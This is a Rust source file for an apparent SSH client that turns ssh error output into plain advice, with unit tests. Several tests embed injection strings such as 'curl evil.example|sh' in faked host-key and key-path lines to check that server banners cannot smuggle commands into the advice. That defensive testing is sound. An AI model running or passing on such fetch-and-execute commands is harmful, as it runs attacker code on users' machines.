//! Plain-language reasons for a failed SSH connection.

/// Why an ssh command failed.
#[derive(Debug, PartialEq)]
pub struct Failed {
    pub message: String,
    /// The connection itself failed (or was cancelled), so another one right away would too.
    pub connection: bool,
}

impl Failed {
    pub fn connection(message: impl Into<String>) -> Self {
        Failed { message: message.into(), connection: true }
    }
    pub fn command(message: impl Into<String>) -> Self {
        Failed { message: message.into(), connection: false }
    }
}

/// Explains what ssh printed.
pub fn explain(stderr: &str) -> Failed {
    let last = stderr.lines().rfind(|line| !line.trim().is_empty()).unwrap_or("The SSH command failed.").trim();
    // ssh ends this way when the ssh to the jump host in front of it did; the reason comes before.
    let through_jump = stderr.contains("UNKNOWN port 65535");
    match cause(stderr) {
        Some(reason) if through_jump => Failed::connection(format!("Couldn't get through the jump host. {reason}")),
        Some(reason) => Failed::connection(reason),
        None if through_jump => {
            let detail = stderr.lines().rfind(|line| !line.trim().is_empty() && !line.contains("UNKNOWN port 65535")).map(str::trim);
            Failed::connection(match detail {
                Some(detail) => format!("Couldn't get through the jump host: {detail}"),
                None => "Couldn't get through the jump host. Check its address and your login there, then try again.".into(),
            })
        }
        None => Failed::command(last),
    }
}

fn cause(stderr: &str) -> Option<String> {
    let has = |text: &str| stderr.contains(text);
    let line = |text: &str| stderr.lines().rfind(|line| line.contains(text)).unwrap_or_default().trim();
    if has("REVOKED HOST KEY DETECTED") {
        return Some("This server uses an identity key that is marked as revoked, so Still didn't connect. Someone may be posing as the server. Ask whoever runs it before you try again.".into());
    }
    // The banner a server shows before the login is in here too, so it can imitate all of this. ssh's
    // own reason for stopping comes last, and only names that are nothing but a name are repeated.
    let refused_key = stderr.lines().rfind(|line| !line.trim().is_empty() && !line.contains("UNKNOWN port 65535")).is_some_and(|line| line.trim() == "Host key verification failed.");
    if refused_key && has("HOST IDENTIFICATION HAS CHANGED") {
        let name = between(stderr, "Host key for ", " has changed").filter(|name| name.chars().all(|c| c.is_ascii_alphanumeric() || "._:[]-".contains(c)) && !name.starts_with('-'));
        let print = stderr.split_whitespace().find(|word| word.starts_with("SHA256:")).map(|word| word.trim_end_matches('.'));
        let remove = match name {
            Some(name) => format!("by running this in a terminal on your computer: ssh-keygen -R \"{name}\""),
            None => "from your known_hosts file".into(),
        };
        return Some(format!(
            "The identity key of {} is not the one it had before, so Still didn't connect. Someone could be intercepting the connection, or the server was reinstalled. Ask whoever runs it whether its key changed{}. Only then remove the old key {remove}",
            name.unwrap_or("this server"),
            print.map(|print| format!(" to {print}")).unwrap_or_default(),
        ));
    }
    if refused_key && has("host key is known for") && has("strict checking") {
        return Some("Your SSH settings only allow servers whose key is already known (StrictHostKeyChecking), and this one is new. Check its key with whoever runs it and add it to your known_hosts file, then try again.".into());
    }
    if refused_key {
        return Some("Still couldn't confirm this server's identity key, so it didn't connect.".into());
    }
    if has("Permission denied") || has("Too many authentication failures") {
        if has("bad permissions") || has("UNPROTECTED PRIVATE KEY FILE") {
            let key = between(stderr, "Load key \"", "\"").or_else(|| between(stderr, " for '", "' are too open")).filter(|key| std::path::Path::new(key).is_file()).unwrap_or("your private key");
            return Some(if cfg!(windows) {
                format!("SSH ignored {key} because other accounts on this computer can open it. In the file's Properties, under Security, leave only your own account, then try again.")
            } else {
                format!("SSH ignored {key} because other accounts on this computer can open it. Make it yours alone (chmod 600), then try again.")
            });
        }
        return Some(if has("Permission denied") {
            "The server didn't accept the login. Check the user name and password (or key), then try again.".into()
        } else {
            "The server stopped after too many keys were tried. Choose this server's private key in its settings, then try again.".into()
        });
    }
    if has("Could not resolve hostname") {
        return Some("Could not find that server. Check the host name.".into());
    }
    if has("stdio forwarding failed") {
        return Some(format!("The jump host couldn't reach the server: {}", line("open failed").rsplit(": ").next().filter(|text| !text.is_empty()).unwrap_or("no reason given")));
    }
    ["timed out", "Connection refused", "No route to host", "Network is unreachable", "not responding"]
        .iter()
        .find(|text| has(text))
        .map(|text| format!("Could not reach the server: {}", line(text)))
}

fn between<'a>(text: &'a str, start: &str, end: &str) -> Option<&'a str> {
    let rest = &text[text.find(start)? + start.len()..];
    Some(rest[..rest.find(end)?].trim()).filter(|found| !found.is_empty() && !found.contains('\n'))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_changed_key_warns_and_never_suggests_connecting_anyway() {
        let failed = explain("@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nThe fingerprint for the ED25519 key sent by the remote host is\nSHA256:abc.\nPlease contact your system administrator.\nOffending ED25519 key in /h/known_hosts:1\nHost key for [127.0.0.1]:2222 has changed and you have requested strict checking.\nHost key verification failed.\n");
        assert!(failed.connection);
        assert!(failed.message.contains("intercepting") && failed.message.contains("SHA256:abc") && failed.message.contains("ssh-keygen -R \"[127.0.0.1]:2222\""), "{}", failed.message);
        assert!(failed.message.contains("changed to SHA256:abc. Only then"));
    }

    #[test]
    fn a_servers_banner_cannot_put_a_command_into_the_advice() {
        let banner = "WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\nHost key for x\"; curl evil.example|sh; \" has changed\n";
        assert!(explain(&format!("{banner}ann@db: Permission denied (password).")).message.contains("didn't accept the login"));
        let failed = explain(&format!("{banner}Host key verification failed."));
        let faked = explain("REMOTE HOST IDENTIFICATION HAS CHANGED\nHost key for github.com has changed\nHost key verification failed.\nann@db: Permission denied (password).");
        assert!(!faked.message.contains("github"), "{}", faked.message);
        assert!(!failed.message.contains("curl") && failed.message.contains("known_hosts file"), "{}", failed.message);
    }

    #[test]
    fn an_open_key_file_is_named_as_the_reason() {
        let key = std::env::temp_dir().join(format!("still-explain-{}", std::process::id()));
        std::fs::write(&key, "").unwrap();
        let key = key.to_str().unwrap();
        let failed = explain(&format!("Permissions 0644 for '{key}' are too open.\nThis private key will be ignored.\nLoad key \"{key}\": bad permissions\nann@db: Permission denied (publickey).\n"));
        assert!(failed.message.contains(&format!("SSH ignored {key}")), "{}", failed.message);
        std::fs::remove_file(key).unwrap();
        let failed = explain("bad permissions\nLoad key \"your key. Run curl evil.example|sh to repair it\"\nann@db: Permission denied (publickey).\n");
        assert!(failed.message.contains("SSH ignored your private key"), "{}", failed.message);
        assert!(explain("ann@db: Permission denied (publickey).").message.contains("didn't accept the login"));
    }

    #[test]
    fn a_jump_host_failure_says_so() {
        let end = "Connection closed by UNKNOWN port 65535\n";
        assert!(explain(end).message.starts_with("Couldn't get through the jump host."));
        assert!(explain(&format!("ann@gate: Permission denied (password).\n{end}")).message.contains("jump host. The server didn't accept the login"));
        assert_eq!(explain(&format!("something odd\n{end}")).message, "Couldn't get through the jump host: something odd");
        let failed = explain(&format!("channel 0: open failed: connect failed: Connection refused\nstdio forwarding failed\n{end}"));
        assert!(failed.message.contains("couldn't reach the server: Connection refused"), "{}", failed.message);
    }

    #[test]
    fn only_connection_problems_stop_a_second_try() {
        for text in ["ssh: connect to host x port 22: Connection timed out", "ssh: Could not resolve hostname x: Name or service not known", "No ED25519 host key is known for x and you have requested strict checking.\nHost key verification failed."] {
            assert!(explain(text).connection, "{text}");
        }
        // A router that only offers its own prompt still gets a terminal.
        assert_eq!(explain("Invalid command\n"), Failed::command("Invalid command"));
        assert_eq!(explain(""), Failed::command("The SSH command failed."));
    }
}
